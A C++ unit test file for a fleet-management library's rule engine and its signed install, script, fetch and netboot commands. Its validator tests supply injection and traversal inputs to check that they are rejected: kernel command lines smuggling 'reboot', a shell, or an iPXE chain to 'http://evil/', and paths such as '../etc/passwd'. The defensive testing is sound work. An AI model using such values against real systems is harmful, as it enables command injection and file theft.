#include "updraft/base/Fs.h"
#include "updraft/fleet/CommandBuilder.h"
#include "updraft/fleet/CommandSigner.h"
#include "updraft/fleet/Presence.h"
#include "updraft/fleet/RuleEngine.h"

#include "Files.h"
#include "Test.h"
#include "Dates.h"
#include "JsonOps.h"
#include "TextOps.h"
#include "updraft/base/Crypto.h"
#include "updraft/base/Text.h"
#include <functional>
#include <cstdint>
#include <string>
#include <string_view>
#include <vector>

using namespace updraft;
using namespace updraft::fleet;

// Qt-side helpers for the std rule API.
[[maybe_unused]] static updraft::base::Json F(const ::updraft::test::JsonMap &m) { return ::updraft::base::Json(m); }
[[maybe_unused]] static std::optional<updraft::fleet::ComplianceRule> fromQ(const ::updraft::base::Json &o, std::string *why = nullptr)
{
    std::string w;
    auto r = updraft::fleet::RuleParser::fromJson(o, &w);
    if (why) *why = w;
    return r;
}
[[maybe_unused]] static ::updraft::base::Json toQ(const updraft::fleet::ComplianceRule &r) { return updraft::fleet::RuleParser::toJson(r); }

static const ::updraft::test::DateTime kNow = ::updraft::test::DateTime(::updraft::test::Date(2026, 12, 17), ::updraft::test::Time(12, 0), ::updraft::test::DateTime::UTC);

static base::TimePoint at(const ::updraft::test::DateTime &t) { return ::updraft::test::DateTime::toStd(t); }
static std::string q(const std::string &s) { return s; }
static std::string enc(const Command &c) { return std::string(CommandCodec::encode(c)); }
static std::optional<Command> dec(const std::string &b, std::string *why = nullptr)
{
    std::string w;
    auto c = CommandCodec::decode(std::string_view(b), &w);
    if (why) *why = q(w);
    return c;
}
static std::string signQ(const Command &c, const std::string &key) { return std::string(CommandSigner::sign(c, std::string_view(key))); }
static VerifiedCommand verifyQ(const std::string &env, const std::string &pub, const CommandContext &ctx)
{
    return CommandVerifier::verify(std::string_view(env), std::string_view(pub), ctx);
}

static ComplianceRule rule(const std::string &json)
{
    const auto r = fromQ(::updraft::test::JsonOps::parse(json));
    return r ? *r : ComplianceRule{};
}

static Command install(std::int64_t serial = 5)
{
    Command c;
    c.id = "cmd-1";
    c.serial = serial;
    c.issued = at(kNow.addSecs(-60));
    c.expires = at(kNow.addSecs(3600));
    c.action = CommandAction::Install;
    c.product = "acme";
    c.version = "2.0.0";
    c.machines = {"abcdef0123456789"};
    return c;
}

class TstFleetLib {
public:
    void presenceUsesIntervalMultiples()
    {
        using P = Presence;
        UPDRAFT_COMPARE(PresenceClassifier::classify(::updraft::test::DateTime::toStd(kNow.addSecs(-60)), ::updraft::test::DateTime::toStd(kNow), 15), P::Online);
        UPDRAFT_COMPARE(PresenceClassifier::classify(::updraft::test::DateTime::toStd(kNow.addSecs(-45 * 60)), ::updraft::test::DateTime::toStd(kNow), 15), P::Stale);
        UPDRAFT_COMPARE(PresenceClassifier::classify(::updraft::test::DateTime::toStd(kNow.addSecs(-150 * 60)), ::updraft::test::DateTime::toStd(kNow), 15), P::Offline);
        UPDRAFT_COMPARE(PresenceClassifier::classify(std::nullopt, ::updraft::test::DateTime::toStd(kNow), 15), P::NeverSeen);
        UPDRAFT_COMPARE(PresenceClassifier::classify(::updraft::test::DateTime::toStd(kNow.addSecs(-60)), ::updraft::test::DateTime::toStd(kNow), 0), P::Online);   // a bad interval is treated as 1 minute
    }

    void ruleParserRejectsBadRules()
    {
        REQUIRE(fromQ(::updraft::test::JsonOps::parse(R"({"id":"a","title":"t","fact":"x","op":"present"})")));
        const std::vector<std::string> bad = {
            R"({"id":"A","title":"t","fact":"x","op":"present"})",
            R"({"id":"a","title":"","fact":"x","op":"present"})",
            R"({"id":"a","title":"t","fact":"bad fact","op":"present"})",
            R"({"id":"a","title":"t","fact":"x","op":"nope"})",
            R"({"id":"a","title":"t","fact":"x","op":"eq"})",
            R"({"id":"a","title":"t","fact":"x","op":"eq","value":[1]})",
            R"({"id":"a","title":"t","fact":"x","op":"version_ge","value":"banana"})",
            R"({"id":"a","title":"t","fact":"x","op":"present","host_group":"no spaces"})",
        };
        for (const std::string &b : bad) {
            std::string why;
            REQUIRE_MESSAGE(!fromQ(::updraft::test::JsonOps::parse(b), &why), (b).c_str());
            REQUIRE(!why.empty());
        }
    }

    void ruleRoundTripsThroughJson()
    {
        const ComplianceRule r = rule(R"({"id":"agent-new","title":"Agent is current","fact":"agent.version","op":"version_ge","value":"1.4.0","host_group":"lab"})");
        const auto again = fromQ(toQ(r));
        REQUIRE(again);
        UPDRAFT_COMPARE(again->id, r.id);
        UPDRAFT_COMPARE(again->hostGroup, std::string("lab"));
        UPDRAFT_COMPARE(again->op, RuleOp::VersionGe);
    }

    void versionRuleComparesSemver()
    {
        const ComplianceRule r = rule(R"({"id":"v","title":"t","fact":"agent.version","op":"version_ge","value":"1.10.0"})");
        UPDRAFT_COMPARE(RuleEngine::evaluate(r, F({{"agent.version", "1.9.0"}}), {}).verdict, Verdict::Fail);   // not a string compare
        UPDRAFT_COMPARE(RuleEngine::evaluate(r, F({{"agent.version", "1.10.0"}}), {}).verdict, Verdict::Pass);
        UPDRAFT_COMPARE(RuleEngine::evaluate(r, F({{"agent.version", "garbage"}}), {}).verdict, Verdict::Fail);
    }

    void missingFactIsUnknownNotPass()
    {
        const ComplianceRule r = rule(R"({"id":"d","title":"t","fact":"disk.free_gb","op":"ge","value":5})");
        const Finding f = RuleEngine::evaluate(r, F({}), {});
        UPDRAFT_COMPARE(f.verdict, Verdict::Unknown);
        REQUIRE(::updraft::base::Text::contains(q(f.evidence), "not reported"));
    }

    void numericAndBoolComparisons()
    {
        const ComplianceRule num = rule(R"({"id":"d","title":"t","fact":"disk.free_gb","op":"ge","value":5})");
        UPDRAFT_COMPARE(RuleEngine::evaluate(num, F({{"disk.free_gb", 12}}), {}).verdict, Verdict::Pass);
        UPDRAFT_COMPARE(RuleEngine::evaluate(num, F({{"disk.free_gb", 4.5}}), {}).verdict, Verdict::Fail);
        UPDRAFT_COMPARE(RuleEngine::evaluate(num, F({{"disk.free_gb", 10}}), {}).verdict, Verdict::Pass);   // 10 >= 5 numerically, not as text
        const ComplianceRule flag = rule(R"({"id":"h","title":"t","fact":"health.ok","op":"eq","value":true})");
        UPDRAFT_COMPARE(RuleEngine::evaluate(flag, F({{"health.ok", true}}), {}).verdict, Verdict::Pass);
        UPDRAFT_COMPARE(RuleEngine::evaluate(flag, F({{"health.ok", false}}), {}).verdict, Verdict::Fail);
    }

    void presentAndAbsent()
    {
        const ComplianceRule present = rule(R"({"id":"p","title":"t","fact":"x","op":"present"})");
        const ComplianceRule absent = rule(R"({"id":"a","title":"t","fact":"x","op":"absent"})");
        UPDRAFT_COMPARE(RuleEngine::evaluate(present, F({}), {}).verdict, Verdict::Fail);
        UPDRAFT_COMPARE(RuleEngine::evaluate(present, F({{"x", 1}}), {}).verdict, Verdict::Pass);
        UPDRAFT_COMPARE(RuleEngine::evaluate(absent, F({}), {}).verdict, Verdict::Pass);
        UPDRAFT_COMPARE(RuleEngine::evaluate(absent, F({{"x", 1}}), {}).verdict, Verdict::Fail);
    }

    void hostGroupScopeAndPassRate()
    {
        const std::vector<ComplianceRule> rules = {
            rule(R"({"id":"all","title":"t","fact":"x","op":"present"})"),
            rule(R"({"id":"lab","title":"t","fact":"y","op":"present","host_group":"lab"})"),
        };
        const std::vector<Finding> f = RuleEngine::evaluateAll(rules, F({{"x", 1}}), {"office"});
        UPDRAFT_COMPARE(f[1].verdict, Verdict::NotApplicable);
        UPDRAFT_COMPARE(RuleEngine::passRate(f), 1.0);
        UPDRAFT_COMPARE(RuleEngine::passRate(RuleEngine::evaluateAll(rules, F({}), {"lab"})), 0.0);   // unknown does not pass
        UPDRAFT_COMPARE(RuleEngine::passRate({}), -1.0);
    }

    void commandCodecRoundTrips()
    {
        const Command c = install();
        const auto back = dec(enc(c));
        REQUIRE(back);
        UPDRAFT_COMPARE(back->id, c.id);
        UPDRAFT_COMPARE(back->serial, c.serial);
        UPDRAFT_COMPARE(back->action, CommandAction::Install);
        UPDRAFT_COMPARE(q(back->version), std::string("2.0.0"));
        UPDRAFT_COMPARE(back->machines, c.machines);
        UPDRAFT_COMPARE(back->expires, c.expires);
    }

    void aSignedCommandCarriesTheAcceptedLicence()
    {
        Command c = install();
        c.acceptLicense = "LGPL-3.0";
        const auto back = dec(enc(c));
        REQUIRE(back);
        UPDRAFT_COMPARE(q(back->acceptLicense), std::string("LGPL-3.0"));
        const auto with = [&](const ::updraft::base::Json &v) { ::updraft::base::Json o = ::updraft::test::JsonOps::parse(enc(install())); o.set("accept_license", v); return ::updraft::base::Json(o).dumpPretty(); };
        REQUIRE(!dec(with(std::string(121, 'x'))));
        REQUIRE(!dec(with("two\nlines")));
        REQUIRE(!dec(with(5)));
        Command rb = install();
        rb.action = CommandAction::Rollback;
        ::updraft::base::Json o = ::updraft::test::JsonOps::parse(enc(rb));
        o.set("accept_license", "x");
        REQUIRE(!dec(::updraft::base::Json(o).dumpPretty()));
    }

    void commandCodecRejectsBadCommands()
    {
        const auto base = [] { return ::updraft::test::JsonOps::parse(enc(install())); };
        const auto without = [&](const char *key) { ::updraft::base::Json o = base(); o.erase(std::string_view(key)); return ::updraft::base::Json(o).dumpPretty(); };
        const auto with = [&](const char *key, const ::updraft::base::Json &v) { ::updraft::base::Json o = base(); o.set(std::string_view(key), v); return ::updraft::base::Json(o).dumpPretty(); };
        for (const std::string &b : {std::string(), std::string("[]"), without("machines"), without("id"), with("serial", 0), with("action", "reformat"),
                                    with("version", "x"), with("v", 2), with("machines", ::updraft::test::JsonOps::array({"NOT-HEX"})), with("expires", "2000-01-01T00:00:00Z"),
                                    std::string(CommandCodec::kMaxPayloadBytes + 1, ' ')}) {
            std::string why;
            REQUIRE_MESSAGE(!dec(b, &why), b.substr(0, 60).c_str());
            REQUIRE(!why.empty());
        }
    }

    void targetingByMachineGroupAndAll()
    {
        Command c = install();
        REQUIRE(c.targets("abcdef0123456789", {}));
        REQUIRE(!c.targets("0000000011111111", {"lab"}));
        c.hostGroups = {"lab"};
        REQUIRE(c.targets("0000000011111111", {"lab"}));
        c.machines.clear();
        c.hostGroups.clear();
        c.allMachines = true;
        REQUIRE(c.targets("anyone", {}));
    }

    void signedCommandVerifies()
    {
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const std::string env = signQ(install(), kp.secretKey);
        REQUIRE(!env.empty());
        const CommandContext ctx{"abcdef0123456789", {}, at(kNow), 4};
        const auto v = verifyQ(env, ::updraft::base::Crypto::toBase64(kp.publicKey), ctx);
        REQUIRE_MESSAGE(v.command.has_value(), v.error.c_str());
        UPDRAFT_COMPARE(v.command->product, std::string("acme"));
    }

    void wrongKeyOrTamperedPayloadIsRefused()
    {
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const auto other = ::updraft::base::Crypto::generateKeyPair();
        const std::string env = signQ(install(), kp.secretKey);
        const CommandContext ctx{"abcdef0123456789", {}, at(kNow), 0};
        REQUIRE(!verifyQ(env, ::updraft::base::Crypto::toBase64(other.publicKey), ctx).command);

        ::updraft::base::Json o = ::updraft::test::JsonOps::parse(env);
        std::string payload = ::updraft::test::TextOps::fromBase64(o["payload"].asString());
        payload = ::updraft::base::Text::replaceAll(payload, "2.0.0", "9.9.9");
        o.set("payload", std::string(::updraft::test::TextOps::toBase64(payload)));
        const auto bad = verifyQ(::updraft::base::Json(o).dumpPretty(), ::updraft::base::Crypto::toBase64(kp.publicKey), ctx);
        REQUIRE(!bad.command);
        UPDRAFT_COMPARE(q(bad.error), std::string("signature verification failed"));
    }

    void expiredReplayedFutureAndForeignCommandsAreRefused()
    {
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const std::string pub = ::updraft::base::Crypto::toBase64(kp.publicKey);
        const std::string env = signQ(install(5), kp.secretKey);
        UPDRAFT_COMPARE(verifyQ(env, pub, {"abcdef0123456789", {}, at(kNow.addDays(1)), 0}).error, std::string("command expired"));
        UPDRAFT_COMPARE(verifyQ(env, pub, {"abcdef0123456789", {}, at(kNow), 5}).error, std::string("command serial already seen"));
        UPDRAFT_COMPARE(verifyQ(env, pub, {"abcdef0123456789", {}, at(kNow.addDays(-1)), 0}).error, std::string("command issued in the future"));
        const auto foreign = verifyQ(env, pub, {"0000000011111111", {}, at(kNow), 0});
        REQUIRE(!foreign.command);
        REQUIRE(foreign.notForThisMachine);
    }

    void malformedEnvelopesAreRefusedWithoutCrashing()
    {
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const std::string pub = ::updraft::base::Crypto::toBase64(kp.publicKey);
        const CommandContext ctx{"abcdef0123456789", {}, at(kNow), 0};
        for (const std::string &b : {std::string(), std::string("null"), std::string("{}"), std::string(R"({"payload":"!!","signature":"!!"})"),
                                    std::string(40000, '{')})
            REQUIRE(!verifyQ(b, pub, ctx).command);
        REQUIRE(!verifyQ(signQ(install(), kp.secretKey), "not a key", ctx).command);
    }

    static Command script()
    {
        Command c = install();
        c.action = CommandAction::RunScript;
        c.product.clear();
        c.version.clear();
        c.script.interpreter = "sh";
        c.script.body = "#!/bin/sh\necho \"héllo\"\n";
        c.script.args = {"--fast", "two words"};
        c.script.timeoutSec = 90;
        c.script.checks = {{"ok", ScriptCheck::Kind::ExitCode, "0", {}}, {"said", ScriptCheck::Kind::OutputContains, "héllo", {}},
                           {"bin", ScriptCheck::Kind::FileExists, "/usr/bin/true", {}},
                           {"probe", ScriptCheck::Kind::Program, "/usr/bin/test", {"-d", "/tmp"}}};
        return c;
    }

    void runScriptRoundTrips()
    {
        const Command c = script();
        std::string why;
        const auto back = dec(enc(c), &why);
        REQUIRE(back);
        UPDRAFT_COMPARE(back->action, CommandAction::RunScript);
        UPDRAFT_COMPARE(back->script.body, c.script.body);
        UPDRAFT_COMPARE(back->script.args, c.script.args);
        UPDRAFT_COMPARE(back->script.timeoutSec, 90);
        UPDRAFT_COMPARE(back->script.checks.size(), std::size_t(4));
        UPDRAFT_COMPARE(back->script.checks[3].args, (std::vector<std::string>{"-d", "/tmp"}));
        UPDRAFT_COMPARE(back->script.checks[1].kind, ScriptCheck::Kind::OutputContains);
        // signed and verified like any command
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const CommandContext ctx{"abcdef0123456789", {}, at(kNow), 0};
        const auto v = verifyQ(signQ(c, kp.secretKey), ::updraft::base::Crypto::toBase64(kp.publicKey), ctx);
        REQUIRE(v.command);
        UPDRAFT_COMPARE(v.command->script.body, c.script.body);
    }

    void runScriptRejectsBadScripts()
    {
        const auto refused = [](Command c, const std::string &expect) {
            std::string why;
            const bool rejected = !dec(enc(c), &why);
            REQUIRE(rejected);
            REQUIRE_MESSAGE(why.find(expect) != std::string::npos, why);
        };
        Command c = script();
        c.script.interpreter = "perl"; refused(c, "interpreter");
        c = script(); c.script.body.clear(); refused(c, "body");
        c = script(); c.script.body = std::string(Script::kMaxBody + 1, 'x'); refused(c, "body");
        c = script(); c.script.body = std::string("a\0b", 3); refused(c, "UTF-8");
        c = script(); c.script.body = "\xff\xfe"; refused(c, "");   // the JSON layer already refuses it
        c = script(); c.script.args = {"a\nb"}; refused(c, "script.args");
        c = script(); c.script.args.assign(33, "x"); refused(c, "script.args");
        c = script(); c.script.timeoutSec = Script::kMaxTimeoutSec + 1; refused(c, "timeout");
        c = script(); c.script.checks.assign(17, {"x", ScriptCheck::Kind::ExitCode, "0", {}}); refused(c, "checks");
        c = script(); c.script.checks = {{"a", ScriptCheck::Kind::ExitCode, "0", {}}, {"a", ScriptCheck::Kind::ExitCode, "1", {}}}; refused(c, "duplicate");
        c = script(); c.script.checks = {{"rel", ScriptCheck::Kind::FileExists, "etc/passwd", {}}}; refused(c, "rel");
        c = script(); c.script.checks = {{"up", ScriptCheck::Kind::FileExists, "/a/../etc/passwd", {}}}; refused(c, "up");
        c = script(); c.script.checks = {{"n", ScriptCheck::Kind::ExitCode, "zero", {}}}; refused(c, "n");
        c = script(); c.script.checks = {{"bad name!", ScriptCheck::Kind::ExitCode, "0", {}}}; refused(c, "check name");
        c = script(); c.script.checks = {{"a", ScriptCheck::Kind::FileExists, "/x", {"arg"}}}; refused(c, "args");
        // a script on another action, and run-script without one
        c = install(); c.script = script().script;
        const std::string wire = enc(script());
        std::string why;
        REQUIRE(!dec(base::Text::replaceAll(wire, "\"run-script\"", "\"install\""), &why));
        REQUIRE(!dec(base::Text::replaceAll(wire, "\"script\":", "\"other\":"), &why));
        REQUIRE(why.find("needs a script") != std::string::npos);
    }

    void builderMakesScriptCommands()
    {
        CommandTarget all;
        all.all = true;
        const auto built = CommandBuilder::buildScript(script().script, all, at(kNow), 0);
        REQUIRE(built.command);
        UPDRAFT_COMPARE(built.command->action, CommandAction::RunScript);
        REQUIRE(!CommandBuilder::buildScript(Script{}, all, at(kNow), 0).command);
        REQUIRE(!CommandBuilder::build(CommandAction::RunScript, {}, {}, all, false, at(kNow), 0).command);
        Script bad = script().script;
        bad.interpreter = "perl";
        REQUIRE(CommandBuilder::buildScript(bad, all, at(kNow), 0).error.find("interpreter") != std::string::npos);
    }

    static Command fetch()
    {
        Command c = install();
        c.action = CommandAction::Fetch;
        c.product.clear();
        c.version.clear();
        c.fetch = {"ubuntu-24.04.1-live-server-amd64.iso", "https://mirror.example.com/releases/24.04/ubuntu-24.04.1-live-server-amd64.iso",
                   std::string(64, 'e'), 2'773'874'688};
        return c;
    }

    void fetchRoundTripsAndIsSigned()
    {
        const Command c = fetch();
        std::string why;
        const auto back = dec(enc(c), &why);
        REQUIRE_MESSAGE(back, why);
        UPDRAFT_COMPARE(back->action, CommandAction::Fetch);
        UPDRAFT_COMPARE(back->fetch.name, c.fetch.name);
        UPDRAFT_COMPARE(back->fetch.url, c.fetch.url);
        UPDRAFT_COMPARE(back->fetch.sha256, c.fetch.sha256);
        UPDRAFT_COMPARE(back->fetch.size, c.fetch.size);
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const CommandContext ctx{"abcdef0123456789", {}, at(kNow), 0};
        const auto v = verifyQ(signQ(c, kp.secretKey), ::updraft::base::Crypto::toBase64(kp.publicKey), ctx);
        REQUIRE(v.command);
        UPDRAFT_COMPARE(v.command->fetch.sha256, c.fetch.sha256);
    }

    // The command names a file, never a path; the address carries no credentials; the hash and size are the file's identity.
    void fetchRejectsBadFiles()
    {
        const auto refused = [](Command c, const std::string &expect) {
            std::string why;
            const bool rejected = !dec(enc(c), &why);
            REQUIRE(rejected);
            REQUIRE_MESSAGE(why.find(expect) != std::string::npos, why);
        };
        for (const char *name : {"../etc/passwd", "a/b.iso", "a\\b.iso", ".hidden", "", "space name.iso", "nul\x01.iso"}) {
            Command c = fetch();
            c.fetch.name = name;
            refused(c, "fetch.name");
        }
        for (const char *url : {"http://mirror.example.com/x.iso", "ftp://mirror.example.com/x.iso", "https://user:pw@mirror.example.com/x.iso",
                                "https://mirror.example.com/x.iso#frag", "https:///x.iso", "file:///etc/passwd", "mirror.example.com/x.iso"}) {
            Command c = fetch();
            c.fetch.url = url;
            refused(c, "fetch.url");
        }
        Command c = fetch();
        c.fetch.sha256 = std::string(63, 'e'); refused(c, "sha256");
        c = fetch(); c.fetch.sha256 = std::string(64, 'E'); refused(c, "sha256");
        c = fetch(); c.fetch.size = 0; refused(c, "size");
        c = fetch(); c.fetch.size = Fetch::kMaxSize + 1; refused(c, "size");
        std::string why;
        std::string other = enc(fetch());   // a file on another action
        other = base::Text::replaceAll(other, "\"action\":\"fetch\"", "\"action\":\"check-now\"");
        REQUIRE(!dec(other, &why));
        REQUIRE_MESSAGE(why.find("fetch belongs") != std::string::npos, why);
        // a fetch with no file at all
        std::string json = enc(fetch());
        const auto at = json.find(",\"fetch\":{");
        REQUIRE(at != std::string::npos);
        json.erase(at, json.find('}', at) - at + 1);
        REQUIRE(!dec(json, &why));
        REQUIRE_MESSAGE(why.find("needs a file") != std::string::npos, why);
        // plain http to this machine is a local mirror, as for pinned vendor downloads
        c = fetch(); c.fetch.url = "http://127.0.0.1:8080/x.iso";
        REQUIRE(dec(enc(c), &why));
    }

    static BootProfile profile(const std::string &mac, const std::string &host)
    {
        BootProfile b;
        b.mac = mac;
        b.hostname = host;
        b.kind = BootProfile::Kind::Debian;
        b.kernel = {"debian-12-linux", std::string(64, 'a')};
        b.initrd = {"debian-12-initrd.gz", std::string(64, 'b')};
        b.cmdline = "console=ttyS0,115200n8 net.ifnames=0";
        b.config = "d-i debian-installer/locale string en_US\nd-i preseed/late_command string wget -q -O- {{done_url}}\n";
        return b;
    }

    static Command netboot()
    {
        Command c = install();
        c.action = CommandAction::Netboot;
        c.product.clear();
        c.version.clear();
        BootProfile u = profile("52:54:00:aa:bb:02", "web02");
        u.kind = BootProfile::Kind::Ubuntu;
        u.iso = {"ubuntu-24.04.1-live-server-amd64.iso", std::string(64, 'c')};
        c.netboot.profiles = {profile("52:54:00:aa:bb:01", "web01"), u};
        return c;
    }

    void netbootRoundTripsAndIsSigned()
    {
        const Command c = netboot();
        std::string why;
        const auto back = dec(enc(c), &why);
        REQUIRE_MESSAGE(back, why);
        UPDRAFT_COMPARE(back->action, CommandAction::Netboot);
        REQUIRE(back->netboot.profiles.size() == 2);
        const BootProfile &u = back->netboot.profiles[1];
        UPDRAFT_COMPARE(u.kind, BootProfile::Kind::Ubuntu);
        UPDRAFT_COMPARE(u.iso.name, c.netboot.profiles[1].iso.name);
        UPDRAFT_COMPARE(u.config, c.netboot.profiles[1].config);
        UPDRAFT_COMPARE(back->netboot.profiles[0].cmdline, c.netboot.profiles[0].cmdline);
        UPDRAFT_COMPARE(enc(*back), enc(c));
        Command clear = netboot();   // an empty set clears the boot server
        clear.netboot.profiles.clear();
        REQUIRE(dec(enc(clear), &why));
        const auto kp = ::updraft::base::Crypto::generateKeyPair();
        const CommandContext ctx{"abcdef0123456789", {}, at(kNow), 0};
        const auto v = verifyQ(signQ(c, kp.secretKey), ::updraft::base::Crypto::toBase64(kp.publicKey), ctx);
        REQUIRE(v.command);
        UPDRAFT_COMPARE(v.command->netboot.profiles[0].mac, std::string("52:54:00:aa:bb:01"));
    }

    // What lands in an iPXE script or a file path is checked: MACs, names, files, the kernel command line.
    void netbootRejectsBadProfiles()
    {
        const auto refused = [](Command c, const std::string &expect) {
            std::string why;
            const bool rejected = !dec(enc(c), &why);
            REQUIRE(rejected);
            REQUIRE_MESSAGE(why.find(expect) != std::string::npos, why);
        };
        using Edit = std::function<void(BootProfile &)>;
        const std::vector<std::pair<Edit, const char *>> cases = {
            {[](BootProfile &b) { b.mac = "52:54:00:AA:BB:01"; }, "mac"},
            {[](BootProfile &b) { b.mac = "52-54-00-aa-bb-01"; }, "mac"},
            {[](BootProfile &b) { b.mac = "52:54:00:aa:bb"; }, "mac"},
            {[](BootProfile &b) { b.hostname = "Web01"; }, "hostname"},
            {[](BootProfile &b) { b.hostname = "web01.lab"; }, "hostname"},
            {[](BootProfile &b) { b.hostname = "-web"; }, "hostname"},
            {[](BootProfile &b) { b.kernel.name = "../vmlinuz"; }, "kernel"},
            {[](BootProfile &b) { b.initrd.sha256 = std::string(63, 'a'); }, "initrd"},
            {[](BootProfile &b) { b.iso = {"x.iso", std::string(64, 'a')}; }, "iso is for ubuntu"},
            {[](BootProfile &b) { b.kind = BootProfile::Kind::Ubuntu; }, "ubuntu needs the iso"},
            {[](BootProfile &b) { b.cmdline = "quiet; reboot"; }, "cmdline"},
            {[](BootProfile &b) { b.cmdline = "x=${net0/mac}"; }, "cmdline"},
            {[](BootProfile &b) { b.cmdline = "a\nchain http://evil/"; }, "cmdline"},
            {[](BootProfile &b) { b.cmdline = "a || shell"; }, "cmdline"},
            {[](BootProfile &b) { b.cmdline = std::string(513, 'a'); }, "cmdline"},
            {[](BootProfile &b) { b.config.clear(); }, "config"},
            {[](BootProfile &b) { b.config = std::string("a\0b", 3); }, "config"},
        };
        for (const auto &[edit, expect] : cases) {
            Command c = netboot();
            edit(c.netboot.profiles[0]);
            refused(c, expect);
        }
        Command c = netboot();
        c.netboot.profiles[1].mac = c.netboot.profiles[0].mac;
        refused(c, "twice");
        c = netboot();
        c.netboot.profiles[1].hostname = c.netboot.profiles[0].hostname;
        refused(c, "twice");
        c = netboot();
        c.netboot.profiles[0].config = std::string(20 * 1024, 'x');
        c.netboot.profiles[1].config = std::string(13 * 1024, 'x');
        refused(c, "32 KiB");
        c = netboot();
        c.netboot.profiles.clear();
        for (int i = 0; i < 65; ++i) {
            char mac[18];
            std::snprintf(mac, sizeof mac, "52:54:00:00:00:%02x", i);
            BootProfile b = profile(mac, "h" + std::to_string(i));
            b.config = "x";
            c.netboot.profiles.push_back(b);
        }
        refused(c, "64 profiles");
        std::string why;
        std::string other = enc(netboot());   // profiles on another action
        other = base::Text::replaceAll(other, "\"action\":\"netboot\"", "\"action\":\"check-now\"");
        REQUIRE(!dec(other, &why));
        REQUIRE_MESSAGE(why.find("netboot belongs") != std::string::npos, why);
        std::string none = enc(netboot());
        none = none.substr(0, none.find(",\"netboot\":")) + none.substr(none.find("],", none.find(",\"netboot\":")) + 1);
        REQUIRE(!dec(none, &why));
        REQUIRE_MESSAGE(why.find("needs its list") != std::string::npos, why);
    }

    void builderMakesNetbootCommands()
    {
        CommandTarget all;
        all.all = true;
        Netboot n;
        BootProfile b = profile("52-54-00-AA-BB-01", "Web01");   // typed by a person: tidied
        b.kernel.sha256 = std::string(64, 'A');
        n.profiles = {b};
        const auto built = CommandBuilder::buildNetboot(n, all, at(kNow), 0);
        REQUIRE_MESSAGE(built.command, built.error);
        UPDRAFT_COMPARE(built.command->netboot.profiles[0].mac, std::string("52:54:00:aa:bb:01"));
        UPDRAFT_COMPARE(built.command->netboot.profiles[0].hostname, std::string("web01"));
        UPDRAFT_COMPARE(built.command->netboot.profiles[0].kernel.sha256, std::string(64, 'a'));
        n.profiles[0].cmdline = "a;b";
        const auto bad = CommandBuilder::buildNetboot(n, all, at(kNow), 0);
        REQUIRE(!bad.command);
        REQUIRE_MESSAGE(bad.error.find("cmdline") != std::string::npos, bad.error);
        REQUIRE(!CommandBuilder::build(CommandAction::Netboot, {}, {}, all, false, at(kNow), 0).command);
    }

    // The file a person writes: answer files next to it as "@name", typed MACs tidied; the starters read back as valid.
    void profilesFilesReadAnswerFilesNextToThem()
    {
        for (const char *kind : {"debian", "ubuntu", "rhel"}) {
            ::updraft::test::TempDir dir;
            const auto e = ProfilesFile::example(kind);
            REQUIRE(!e.profiles.empty());
            REQUIRE(base::Fs::writeFileAtomic(dir.filePath(std::string("profiles.json")), e.profiles));
            REQUIRE(base::Fs::writeFileAtomic(dir.filePath(e.configName), e.config));
            Netboot n;
            std::string why;
            REQUIRE_MESSAGE(ProfilesFile::read(dir.filePath(std::string("profiles.json")), &n, &why), why);
            REQUIRE(n.profiles.size() == 1);
            UPDRAFT_COMPARE(Netboot::kindName(n.profiles[0].kind), std::string(kind));
            REQUIRE(n.profiles[0].config.find("{{done_url}}") != std::string::npos);
        }
        REQUIRE(ProfilesFile::example("windows").profiles.empty());
        Netboot n;
        std::string why;
        const std::string sha(64, 'A');
        const std::string typed = R"([{"mac":"52-54-00-AB-CD-EF","hostname":"Lab02","kind":"debian","kernel":{"name":"k","sha256":")" + sha +
                                  R"("},"initrd":{"name":"i","sha256":")" + sha + R"("},"config":"x"}])";
        REQUIRE_MESSAGE(ProfilesFile::parse(typed, ".", &n, &why), why);
        UPDRAFT_COMPARE(n.profiles[0].mac, std::string("52:54:00:ab:cd:ef"));
        REQUIRE(!ProfilesFile::parse(base::Text::replaceAll(typed, "\"config\":\"x\"", "\"config\":\"@../secret\""), ".", &n, &why));
        REQUIRE_MESSAGE(why.find("next to the profiles file") != std::string::npos, why);
        REQUIRE(!ProfilesFile::parse(base::Text::replaceAll(typed, "\"config\":\"x\"", "\"config\":\"@absent.cfg\""), "/nonexistent", &n, &why));
        REQUIRE(!ProfilesFile::parse("{", ".", &n, &why));
        REQUIRE(ProfilesFile::parse(R"({"profiles":[]})", ".", &n, &why));
        REQUIRE(n.profiles.empty());
    }

    void builderMakesFetchCommands()
    {
        CommandTarget all;
        all.all = true;
        Fetch f = fetch().fetch;
        f.sha256 = std::string(64, 'E');   // pasted in capitals: the builder lowers it
        const auto built = CommandBuilder::buildFetch(f, all, at(kNow), 0);
        REQUIRE_MESSAGE(built.command, built.error);
        UPDRAFT_COMPARE(built.command->fetch.sha256, std::string(64, 'e'));
        REQUIRE(!CommandBuilder::build(CommandAction::Fetch, {}, {}, all, false, at(kNow), 0).command);
        f.url = "http://mirror.example.com/x.iso";
        REQUIRE(CommandBuilder::buildFetch(f, all, at(kNow), 0).error.find("https") != std::string::npos);
        f = fetch().fetch;
        f.size = 0;
        REQUIRE(!CommandBuilder::buildFetch(f, all, at(kNow), 0).command);
    }
};

UPDRAFT_CASE(TstFleetLib, presenceUsesIntervalMultiples)
UPDRAFT_CASE(TstFleetLib, ruleParserRejectsBadRules)
UPDRAFT_CASE(TstFleetLib, ruleRoundTripsThroughJson)
UPDRAFT_CASE(TstFleetLib, versionRuleComparesSemver)
UPDRAFT_CASE(TstFleetLib, missingFactIsUnknownNotPass)
UPDRAFT_CASE(TstFleetLib, numericAndBoolComparisons)
UPDRAFT_CASE(TstFleetLib, presentAndAbsent)
UPDRAFT_CASE(TstFleetLib, hostGroupScopeAndPassRate)
UPDRAFT_CASE(TstFleetLib, commandCodecRoundTrips)
UPDRAFT_CASE(TstFleetLib, aSignedCommandCarriesTheAcceptedLicence)
UPDRAFT_CASE(TstFleetLib, commandCodecRejectsBadCommands)
UPDRAFT_CASE(TstFleetLib, targetingByMachineGroupAndAll)
UPDRAFT_CASE(TstFleetLib, signedCommandVerifies)
UPDRAFT_CASE(TstFleetLib, wrongKeyOrTamperedPayloadIsRefused)
UPDRAFT_CASE(TstFleetLib, expiredReplayedFutureAndForeignCommandsAreRefused)
